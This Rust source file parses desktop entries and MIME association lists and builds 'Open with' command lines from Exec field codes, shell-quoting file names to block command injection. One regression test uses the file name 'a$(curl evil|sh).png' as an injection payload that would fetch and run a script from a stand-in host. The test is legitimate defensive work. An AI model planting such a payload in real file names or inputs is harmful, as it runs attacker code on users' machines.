//! Desktop entries (`*.desktop`): applications for a MIME type ("Open with") and starting them with a file.
//! Sources: `mimeapps.list` (defaults, added and removed associations) and `applications/mimeinfo.cache`.

use super::mime::MimeDb;
use super::xdg;
use crate::AppInfo;
use std::collections::HashSet;
use std::path::{Path, PathBuf};

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct DesktopEntry {
    pub name: String,
    pub exec: Option<String>,
    pub icon: Option<String>,
    /// `Hidden=true`: the entry counts as deleted. (`NoDisplay` only keeps it out of menus; "Open with" lists it.)
    pub hidden: bool,
    pub terminal: bool,
}

impl DesktopEntry {
    pub fn load(path: &Path) -> Option<DesktopEntry> {
        // Any listed `*.desktop` item gets here: a regular file of sensible size only.
        let data = super::icons::read_regular(path, 256 * 1024)?;
        Some(parse(&String::from_utf8_lossy(&data), &xdg::languages()))
    }
}

/// Parses the `[Desktop Entry]` group, preferring `Name[<lang>]` over `Name`.
pub fn parse(text: &str, langs: &[String]) -> DesktopEntry {
    let mut entry = DesktopEntry::default();
    let mut in_group = false;
    let mut name_rank = usize::MAX;
    for line in text.lines().map(str::trim) {
        if line.starts_with('[') {
            in_group = line == "[Desktop Entry]";
            continue;
        }
        let Some((key, value)) = line.split_once('=').filter(|_| in_group) else { continue };
        let (key, value) = (key.trim(), value.trim());
        match key {
            "Exec" => entry.exec = Some(value.to_owned()),
            "Icon" => entry.icon = Some(value.to_owned()).filter(|v| !v.is_empty()),
            "Hidden" => entry.hidden = value == "true",
            "Terminal" => entry.terminal = value == "true",
            "Name" if name_rank == usize::MAX => {
                entry.name = value.to_owned();
                name_rank = langs.len();
            }
            _ => {
                let lang = key.strip_prefix("Name[").and_then(|k| k.strip_suffix(']'));
                if let Some(rank) = lang.and_then(|l| langs.iter().position(|want| want == l))
                    && rank < name_rank
                {
                    entry.name = value.to_owned();
                    name_rank = rank;
                }
            }
        }
    }
    entry
}

/// Entries of one group of a `mimeapps.list` / `mimeinfo.cache` file for `mime`.
pub fn list_entries(text: &str, group: &str, mime: &str) -> Vec<String> {
    let mut in_group = false;
    let mut result = Vec::new();
    for line in text.lines().map(str::trim) {
        if line.starts_with('[') {
            in_group = line == group;
        } else if in_group
            && let Some((key, value)) = line.split_once('=')
            && key.trim() == mime
        {
            result.extend(value.split(';').map(str::trim).filter(|v| !v.is_empty()).map(str::to_owned));
        }
    }
    result
}

fn find_desktop_file(id: &str) -> Option<PathBuf> {
    xdg::data_dirs().into_iter().map(|d| d.join("applications").join(id)).find(|p| p.is_file())
}

/// Applications for `path`: the default first, then the other associations of its type and parent types.
pub fn apps_for(path: &Path) -> Vec<AppInfo> {
    let db = MimeDb::get();
    // The type and its parent types, breadth first.
    let mut types = vec![db.type_for_path(path).to_owned()];
    let mut next = 0;
    while next < types.len() && types.len() < 16 {
        let parents: Vec<String> = db.parents(&types[next]).into_iter().map(str::to_owned).collect();
        for parent in parents {
            if !types.contains(&parent) {
                types.push(parent);
            }
        }
        next += 1;
    }
    let mime_lists: Vec<String> = xdg::config_dirs()
        .into_iter()
        .chain(xdg::data_dirs().into_iter().map(|d| d.join("applications")))
        .filter_map(|d| std::fs::read_to_string(d.join("mimeapps.list")).ok())
        .collect();
    let caches: Vec<String> = xdg::data_dirs()
        .into_iter()
        .filter_map(|d| std::fs::read_to_string(d.join("applications/mimeinfo.cache")).ok())
        .collect();
    let mut ids: Vec<String> = Vec::new();
    let mut removed = HashSet::new();
    for mime in &types {
        for list in &mime_lists {
            ids.extend(list_entries(list, "[Default Applications]", mime));
            removed.extend(list_entries(list, "[Removed Associations]", mime));
        }
        for list in &mime_lists {
            ids.extend(list_entries(list, "[Added Associations]", mime));
        }
        for cache in &caches {
            ids.extend(list_entries(cache, "[MIME Cache]", mime));
        }
    }
    let mut seen = HashSet::new();
    let mut apps = Vec::new();
    for id in ids {
        if removed.contains(&id) || !seen.insert(id.clone()) {
            continue;
        }
        let Some(entry) = find_desktop_file(&id).and_then(|p| DesktopEntry::load(&p)) else { continue };
        let (Some(exec), false) = (entry.exec, entry.hidden) else { continue };
        let is_default = apps.is_empty();
        apps.push(AppInfo { id, name: entry.name, exec, icon: entry.icon, is_default, terminal: entry.terminal });
    }
    apps
}

/// Splits an `Exec` value into arguments (double quotes with `\"`, `\\`, `` \` ``, `\$` escapes).
pub fn split_exec(exec: &str) -> Vec<String> {
    split_marked(exec).into_iter().map(|arg| arg.text).collect()
}

/// One argument of an `Exec` value, with the byte offsets of the `%` signs that stood inside a quoted string with
/// more in it than the field code (`sh -c "convert %f out.png"`): such a string is a command line for another
/// program, so what the code expands to must be quoted for a shell there.
struct ExecArg {
    text: String,
    quoted_codes: Vec<usize>,
}

fn split_marked(exec: &str) -> Vec<ExecArg> {
    let mut args = Vec::new();
    let mut current = ExecArg { text: String::new(), quoted_codes: Vec::new() };
    let (mut quoted, mut has_arg) = (false, false);
    // Where the open quoted string starts in `current.text`, and how many marks it had before.
    let (mut segment_start, mut segment_marks) = (0, 0);
    let mut chars = exec.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                if quoted {
                    // `"%f"`: the quotes only keep the code one argument, no other program parses it.
                    let segment = &current.text[segment_start..];
                    if segment.len() == 2 && segment.starts_with('%') {
                        current.quoted_codes.truncate(segment_marks);
                    }
                } else {
                    (segment_start, segment_marks) = (current.text.len(), current.quoted_codes.len());
                }
                quoted = !quoted;
                has_arg = true;
            }
            '\\' if quoted => current.text.extend(chars.next()),
            ' ' | '\t' if !quoted => {
                if has_arg {
                    args.push(std::mem::replace(
                        &mut current,
                        ExecArg { text: String::new(), quoted_codes: Vec::new() },
                    ));
                    has_arg = false;
                }
            }
            _ => {
                if c == '%' && quoted {
                    current.quoted_codes.push(current.text.len());
                }
                current.text.push(c);
                has_arg = true;
            }
        }
    }
    if has_arg {
        args.push(current);
    }
    args
}

/// `value` as one word for a POSIX shell: in single quotes, a `'` as `'\''` (GLib's `g_shell_quote`).
fn shell_quote(value: &str) -> String {
    format!("'{}'", value.replace('\'', r"'\''"))
}

/// Command line for starting `app` with `file`: field codes expanded (also inside an argument, `--file=%f`), the
/// file appended if the entry has none; an entry with `Terminal=true` runs inside `terminal` (the desktop's
/// terminal with its option for a command to run, [`super::terminal::run_prefix`]). A code inside a quoted command
/// string (`sh -c "convert %f out.png"`) expands shell-quoted, as in GLib, so a file name cannot add commands.
pub fn command_line(app: &AppInfo, file: &Path, terminal: Option<Vec<String>>) -> Vec<String> {
    let path = file.to_string_lossy().into_owned();
    let uri = xdg::file_uri(file);
    let mut used_file = false;
    let mut result = if app.terminal { terminal.unwrap_or_default() } else { Vec::new() };
    for ExecArg { text: arg, quoted_codes } in split_marked(&app.exec) {
        match arg.as_str() {
            "%i" if quoted_codes.is_empty() => {
                if let Some(icon) = &app.icon {
                    result.extend(["--icon".to_owned(), icon.clone()]);
                }
            }
            _ => {
                let mut out = String::with_capacity(arg.len());
                let mut chars = arg.char_indices();
                while let Some((at, c)) = chars.next() {
                    if c != '%' {
                        out.push(c);
                        continue;
                    }
                    let push = |out: &mut String, value: &str| {
                        if quoted_codes.contains(&at) {
                            out.push_str(&shell_quote(value));
                        } else {
                            out.push_str(value);
                        }
                    };
                    match chars.next().map(|(_, code)| code) {
                        Some('f' | 'F') => {
                            push(&mut out, &path);
                            used_file = true;
                        }
                        Some('u' | 'U') => {
                            push(&mut out, &uri);
                            used_file = true;
                        }
                        Some('c') => push(&mut out, &app.name),
                        Some('%') => out.push('%'),
                        // Deprecated and unknown codes are dropped.
                        _ => {}
                    }
                }
                // A field code of its own that expands to nothing (`%k`) is no argument at all.
                if !out.is_empty() || !arg.starts_with('%') {
                    result.push(out);
                }
            }
        }
    }
    if !used_file {
        result.push(path);
    }
    result
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parse_entry() {
        let text = "[Desktop Entry]\nName=Text Editor\nName[de]=Texteditor\nExec=gnome-text-editor %U\nIcon=org.gnome.TextEditor\n[Desktop Action new]\nName=New\nExec=other\n";
        let entry = parse(text, &["de_DE".into(), "de".into()]);
        assert_eq!(entry.name, "Texteditor");
        assert_eq!(entry.exec.as_deref(), Some("gnome-text-editor %U"));
        assert_eq!(parse(text, &[]).name, "Text Editor");
        assert!(parse("[Desktop Entry]\nHidden=true\n", &[]).hidden);
        assert!(parse("[Desktop Entry]\nTerminal=true\n", &[]).terminal);
    }

    /// `NoDisplay=true` hid the entry from "Open with" (it only keeps it out of menus).
    #[test]
    fn entries_kept_out_of_menus_still_open_files() {
        let entry = parse("[Desktop Entry]\nName=Viewer\nExec=viewer %f\nNoDisplay=true\n", &[]);
        assert!(!entry.hidden);
    }

    #[test]
    fn mime_lists() {
        let text =
            "[Default Applications]\ntext/plain=a.desktop;b.desktop;\n[Added Associations]\ntext/plain=c.desktop\n";
        assert_eq!(list_entries(text, "[Default Applications]", "text/plain"), ["a.desktop", "b.desktop"]);
        assert_eq!(list_entries(text, "[Added Associations]", "text/plain"), ["c.desktop"]);
        assert!(list_entries(text, "[Added Associations]", "image/png").is_empty());
    }

    #[test]
    fn exec_expansion() {
        assert_eq!(split_exec(r#"sh -c "echo \"a b\"" x"#), ["sh", "-c", "echo \"a b\"", "x"]);
        assert_eq!(split_exec(r#"app "" end"#), ["app", "", "end"]);
        let app = AppInfo {
            id: "e.desktop".into(),
            name: "Ed".into(),
            exec: "ed --title=%c %i %U".into(),
            icon: Some("ed".into()),
            is_default: true,
            terminal: false,
        };
        let file = Path::new("/tmp/a b.txt");
        assert_eq!(command_line(&app, file, None), ["ed", "--title=Ed", "--icon", "ed", "file:///tmp/a%20b.txt"]);
        let plain = AppInfo { exec: "viewer".into(), ..app.clone() };
        assert_eq!(command_line(&plain, file, None), ["viewer", "/tmp/a b.txt"]);
        let empty = AppInfo { exec: "viewer %k %f".into(), ..app };
        assert_eq!(command_line(&empty, file, None), ["viewer", "/tmp/a b.txt"]);
    }

    /// Field codes inside an argument were passed on as they were, and the file was appended a second time.
    #[test]
    fn field_codes_inside_an_argument() {
        let app = AppInfo {
            id: "v.desktop".into(),
            name: "V".into(),
            exec: "viewer --file=%f --rate=100%%".into(),
            icon: None,
            is_default: true,
            terminal: false,
        };
        assert_eq!(command_line(&app, Path::new("/x/50%.txt"), None), ["viewer", "--file=/x/50%.txt", "--rate=100%"]);
    }

    /// A field code inside a quoted command string expanded raw: `sh -c "convert %f out.png"` ran commands from the
    /// file name `a$(curl evil|sh).png`.
    #[test]
    fn field_codes_in_a_quoted_command_are_shell_quoted() {
        let app = AppInfo {
            id: "c.desktop".into(),
            name: "C".into(),
            exec: r#"sh -c "convert %f out.png""#.into(),
            icon: None,
            is_default: true,
            terminal: false,
        };
        let file = Path::new("/x/a$(curl evil|sh)'s.png");
        assert_eq!(command_line(&app, file, None), ["sh", "-c", r"convert '/x/a$(curl evil|sh)'\''s.png' out.png"]);
        // Quotes around the code alone only keep it one argument.
        let single = AppInfo { exec: r#"viewer "%f" --x="%f""#.into(), ..app.clone() };
        assert_eq!(
            command_line(&single, file, None),
            ["viewer", "/x/a$(curl evil|sh)'s.png", "--x=/x/a$(curl evil|sh)'s.png"]
        );
        let rate = AppInfo { exec: r#"sh -c "v --rate=100%% %f""#.into(), ..app };
        assert_eq!(command_line(&rate, Path::new("/a"), None), ["sh", "-c", "v --rate=100% '/a'"]);
    }

    /// `Terminal=true` was ignored: vim started without a window.
    #[test]
    fn terminal_programs_run_in_the_terminal() {
        let app = AppInfo {
            id: "vim.desktop".into(),
            name: "Vim".into(),
            exec: "vim %F".into(),
            icon: None,
            is_default: true,
            terminal: true,
        };
        let terminal = Some(vec!["kgx".to_owned(), "--".to_owned()]);
        assert_eq!(command_line(&app, Path::new("/a.txt"), terminal.clone()), ["kgx", "--", "vim", "/a.txt"]);
        let windowed = AppInfo { terminal: false, ..app };
        assert_eq!(command_line(&windowed, Path::new("/a.txt"), terminal), ["vim", "/a.txt"]);
    }
}
